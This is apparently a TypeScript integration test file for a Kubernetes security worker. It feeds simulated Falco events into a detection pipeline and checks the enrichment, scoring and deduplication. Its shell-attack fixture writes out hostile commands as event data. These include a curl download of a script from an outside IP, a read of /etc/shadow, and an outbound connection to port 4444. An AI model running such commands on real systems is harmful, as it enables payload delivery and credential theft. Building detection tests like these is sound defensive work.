// Integration tests for enrichment and detection in the worker (step 5).
// Need Redis and Postgres (docker compose up -d); use kubeshield_test and a
// prefixed stream, so they never touch dev data.
import { randomBytes, randomUUID } from 'node:crypto';
import { Redis } from 'ioredis';
import pg from 'pg';
import { pino } from 'pino';
import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, it } from 'vitest';
import type { RuleSet } from '@kubeshield/detection';
import {
  encodePayload,
  falcoEventSchema,
  parseConfig,
  sampleFalcoEvent,
  streamNames,
  withDatabase,
  workerConfigSchema,
} from '@kubeshield/shared';
import { processBatch, type Ctx, type Entry } from './batch.js';
import { Consumer } from './consumer.js';
import type { DetectionCtx } from './detect.js';
import { LOOKUP_SQL } from './enrich.js';
import { RuleWatcher } from './rules.js';
import { ensureGroup } from './streamIo.js';

const prefix = `test:detect:${randomUUID()}:`;
const names = streamNames(prefix);
const env = {
  REDIS_URL: process.env.REDIS_URL ?? 'redis://127.0.0.1:6379',
  DATABASE_URL: withDatabase(process.env.DATABASE_URL ?? '', 'kubeshield_test'),
  STREAM_PREFIX: prefix,
  LOG_LEVEL: 'silent',
  WORKER_BLOCK_MS: '100',
};

// Logs are captured so tests can check what the worker reported.
const logs: Record<string, unknown>[] = [];
const logger = pino({ level: 'info' }, { write: (line: string) => void logs.push(JSON.parse(line)) });

const POD_UID = `test-detect-${randomUUID()}`;
const FULL_ID = randomBytes(32).toString('hex');
const SHORT_ID = FULL_ID.slice(0, 12);

let redis: Redis;
let pool: pg.Pool;
let detection: DetectionCtx;
const consumers: Consumer[] = [];
const ownRedis: Redis[] = [];

function fields(extra: Record<string, unknown>): Record<string, unknown> {
  return {
    'k8s.ns.name': 'payments',
    'k8s.pod.name': 'payments-7fbb7fc75c-t9lgz',
    'container.id': SHORT_ID,
    'container.name': 'web',
    'container.image.repository': 'busybox',
    'user.name': 'root',
    ...extra,
  };
}

// The four events of the shell-attack scenario, aimed at the synthetic workload.
const SHELL_ATTACK = [
  { rule: 'Terminal shell in container', priority: 'Notice', output_fields: fields({ 'proc.name': 'bash', 'proc.cmdline': 'bash' }) },
  {
    rule: 'Launch Suspicious Network Tool in Container',
    priority: 'Warning',
    output_fields: fields({ 'proc.name': 'curl', 'proc.cmdline': 'curl http://203.0.113.7:8080/tool.sh -o /tmp/tool.sh' }),
  },
  {
    rule: 'Read sensitive file untrusted',
    priority: 'Error',
    output_fields: fields({ 'proc.name': 'cat', 'proc.cmdline': 'cat /etc/shadow', 'fd.name': '/etc/shadow' }),
  },
  {
    rule: 'Unexpected outbound connection destination',
    priority: 'Critical',
    output_fields: fields({ 'proc.name': 'curl', 'proc.cmdline': 'curl 203.0.113.7:4444', 'fd.sip': '203.0.113.7', 'fd.sport': 4444 }),
  },
];

async function add(overrides: Record<string, unknown>, extra: Record<string, string> = {}): Promise<string> {
  const id = randomUUID();
  const event = falcoEventSchema.parse(sampleFalcoEvent(overrides));
  const flat = Object.entries(extra).flat();
  await redis.xadd(names.raw, '*', 'event_id', id, 'payload', encodePayload(event, new Date()), ...flat);
  return id;
}

async function readAll(): Promise<Entry[]> {
  await ensureGroup(redis, names);
  const raw = (await redis.call('XREADGROUP', 'GROUP', names.group, 'tester', 'COUNT', 100, 'STREAMS', names.raw, '>')) as
    | [string, [string, string[]][]][]
    | null;
  return (raw?.[0]?.[1] ?? []).map(([id, flat]) => {
    const f: Record<string, string> = {};
    for (let i = 0; i + 1 < flat.length; i += 2) f[flat[i]!] = flat[i + 1]!;
    return { id, fields: f };
  });
}

const ctx = (over: Partial<Ctx> = {}): Ctx => ({ redis, pool, names, maxDeliveries: 5, logger, detection, ...over });
const query = async <T = Record<string, unknown>>(sql: string, values: unknown[] = []) => (await pool.query(sql, values)).rows as T[];

async function waitFor(check: () => Promise<boolean>, what: string, ms = 8000): Promise<void> {
  const end = Date.now() + ms;
  while (Date.now() < end) {
    if (await check()) return;
    await new Promise((r) => setTimeout(r, 25));
  }
  throw new Error(`timed out waiting for: ${what}`);
}

beforeAll(async () => {
  redis = new Redis(env.REDIS_URL);
  pool = new pg.Pool({ connectionString: env.DATABASE_URL, max: 4 });
  const rules = new RuleWatcher({ rulesFile: 'rules/detections.yaml', suppressionsFile: 'rules/suppressions.yaml', pollMs: 60_000, logger });
  await rules.start();
  rules.stop();
  detection = { rules, protectedNamespaces: new Set(['payments', 'platform']) };
  await pool.query(
    `INSERT INTO workloads (pod_uid, namespace, pod_name, node_name, owner_kind, owner_name, service_account, labels)
     VALUES ($1, 'payments', 'payments-7fbb7fc75c-t9lgz', 'kubeshield-worker', 'Deployment', 'payments', 'payments', '{"app":"payments"}')`,
    [POD_UID],
  );
  await pool.query(
    `INSERT INTO workload_containers (container_id, container_id_short, pod_uid, container_name, kind, image)
     VALUES ($1, $2, $3, 'web', 'app', 'busybox:1.38.0')`,
    [FULL_ID, SHORT_ID, POD_UID],
  );
});
beforeEach(async () => {
  await pool.query('TRUNCATE events CASCADE');
  await redis.del(names.raw, names.dead);
  logs.length = 0;
});
afterEach(async () => {
  await Promise.all(consumers.splice(0).map((c) => c.stop()));
  await Promise.all(ownRedis.splice(0).map((r) => r.quit()));
});
afterAll(async () => {
  await pool.query('TRUNCATE events CASCADE');
  await pool.query('DELETE FROM workloads WHERE pod_uid = $1', [POD_UID]); // its containers go with it
  await redis.del(names.raw, names.dead);
  await redis.quit();
  await pool.end();
});

describe('worker: enrichment and detection', () => {
  it('shell-attack against a known workload: 4 enriched events and their detections, end to end', async () => {
    for (const e of SHELL_ATTACK) await add(e);
    const own = new Redis(env.REDIS_URL, { maxRetriesPerRequest: null });
    ownRedis.push(own);
    const c = new Consumer({ config: parseConfig(workerConfigSchema, env), redis: own, pool, logger, detection });
    consumers.push(c);
    c.start();
    await waitFor(async () => (await query('SELECT 1 FROM events WHERE detected_at IS NOT NULL')).length === 4, '4 detected events');

    const events = await query<{ rule: string; enrichment_status: string; workload_kind: string; workload_name: string; node_name: string; pod_uid: string }>(
      'SELECT rule, enrichment_status, workload_kind, workload_name, node_name, pod_uid FROM events ORDER BY occurred_at, rule',
    );
    expect(events).toHaveLength(4);
    for (const e of events) {
      expect(e).toMatchObject({
        enrichment_status: 'enriched',
        workload_kind: 'Deployment',
        workload_name: 'payments',
        node_name: 'kubeshield-worker',
        pod_uid: POD_UID,
      });
    }
    const detections = await query<{ rule_id: string; score_final: number }>('SELECT rule_id, score_final FROM detections ORDER BY rule_id');
    expect(detections.length).toBeGreaterThanOrEqual(4);
    expect(detections.map((d) => d.rule_id)).toEqual(['KS-RT-001', 'KS-RT-002', 'KS-RT-002', 'KS-RT-004', 'KS-RT-006', 'KS-RT-007']);
    // payments is protected: /etc/shadow scores 70 + 10.
    expect(detections.find((d) => d.rule_id === 'KS-RT-004')?.score_final).toBe(80);

    const batchLog = logs.find((l) => l.msg === 'batch');
    expect(batchLog).toMatchObject({ read: 4, inserted: 4, enriched: 4, missing: 0, detections: 6, suppressed: 0 });
  });

  it('a whole batch costs one workload lookup query', async () => {
    for (const e of SHELL_ATTACK) await add(e);
    let lookups = 0;
    const counting = new Proxy(pool, {
      get(target, prop, receiver) {
        if (prop === 'query') {
          return (text: string, values?: unknown[]) => {
            if (text === LOOKUP_SQL) lookups += 1;
            return target.query(text, values);
          };
        }
        const v = Reflect.get(target, prop, receiver);
        return typeof v === 'function' ? v.bind(target) : v;
      },
    });
    const stats = await processBatch(ctx({ pool: counting }), await readAll(), false);
    expect(stats.read).toBe(4);
    expect(lookups).toBe(1);
  });

  it('marks unknown containers missing and host events not_applicable, and still detects', async () => {
    await add({ output_fields: fields({ 'container.id': 'ffffffffffff', 'proc.name': 'bash' }) });
    await add({ output_fields: { 'container.id': 'host', 'proc.name': 'bash', 'k8s.ns.name': 'payments' } });
    const stats = await processBatch(ctx(), await readAll(), false);
    expect(stats).toMatchObject({ inserted: 2, enriched: 0, missing: 1 });
    const rows = await query<{ container_id: string; enrichment_status: string; workload_name: string | null }>(
      'SELECT container_id, enrichment_status, workload_name FROM events ORDER BY container_id',
    );
    expect(rows).toEqual([
      { container_id: 'ffffffffffff', enrichment_status: 'missing', workload_name: null },
      { container_id: 'host', enrichment_status: 'not_applicable', workload_name: null },
    ]);
    expect((await query('SELECT 1 FROM detections WHERE rule_id = $1', ['KS-RT-001'])).length).toBe(2);
  });

  it('a redelivered message creates no duplicate event and no duplicate detections', async () => {
    for (const e of SHELL_ATTACK) await add(e);
    const entries = await readAll();
    const first = await processBatch(ctx(), entries, false);
    expect(first).toMatchObject({ inserted: 4, detections: 6 });
    const again = await processBatch(ctx(), entries, false); // as if the ack never happened
    expect(again).toMatchObject({ inserted: 0, duplicates: 4, detections: 0 });
    expect((await query('SELECT 1 FROM detections')).length).toBe(6);
  });

  it('an engine error stores the event without detections, logs the event and rule, and leaves detected_at null', async () => {
    const real = detection.rules.current()!;
    const broken: RuleSet = {
      ...real,
      rules: real.rules.map((r) =>
        r.id === 'KS-RT-004'
          ? {
              ...r,
              match: () => {
                throw new Error('rule bug');
              },
            }
          : r,
      ),
    };
    const id = await add(SHELL_ATTACK[2]!);
    const stats = await processBatch(ctx({ detection: { ...detection, rules: { current: () => broken } } }), await readAll(), false);
    expect(stats).toMatchObject({ inserted: 1, detections: 0 });
    const [row] = await query<{ detected_at: Date | null; enrichment_status: string }>(
      'SELECT detected_at, enrichment_status FROM events WHERE event_id = $1',
      [id],
    );
    expect(row).toEqual({ detected_at: null, enrichment_status: 'enriched' });
    expect(logs.find((l) => l.level === 50)).toMatchObject({ event_id: id, rule_id: 'KS-RT-004', err: 'rule KS-RT-004 failed: rule bug' });
  });

  it('with no rules loaded, events are still stored, with detected_at null', async () => {
    await add(SHELL_ATTACK[0]!);
    const stats = await processBatch(ctx({ detection: { ...detection, rules: { current: () => null } } }), await readAll(), false);
    expect(stats).toMatchObject({ inserted: 1, detections: 0 });
    expect(await query('SELECT detected_at FROM events')).toEqual([{ detected_at: null }]);
  });

  it('reads ks.pod_uid only from watcher messages: a runtime sender cannot pick a pod', async () => {
    const spoof = { output_fields: { 'ks.pod_uid': POD_UID, 'proc.name': 'bash', 'container.id': 'eeeeeeeeeeee' } };
    const runtimeId = await add(spoof);
    const watcherId = await add(
      { rule: 'K8S Config: Privileged container', priority: 'Critical', output_fields: { 'ks.pod_uid': POD_UID, 'ks.check_id': 'privileged', 'k8s.ns.name': 'payments' } },
      { origin: 'k8s-watch' },
    );
    await processBatch(ctx(), await readAll(), false);
    const rows = await query<{ event_id: string; origin: string; pod_uid: string | null; enrichment_status: string }>(
      'SELECT event_id, origin, pod_uid, enrichment_status FROM events',
    );
    expect(rows.find((r) => r.event_id === runtimeId)).toMatchObject({ origin: 'runtime', pod_uid: null, enrichment_status: 'missing' });
    expect(rows.find((r) => r.event_id === watcherId)).toMatchObject({ origin: 'k8s-watch', pod_uid: POD_UID, enrichment_status: 'enriched' });
    // The config rule fires only for the watcher event, with the protected-namespace modifier.
    expect(await query('SELECT event_id, rule_id, score_final FROM detections WHERE rule_id = $1', ['KS-CFG-001'])).toEqual([
      { event_id: watcherId, rule_id: 'KS-CFG-001', score_final: 90 },
    ]);
  });
});
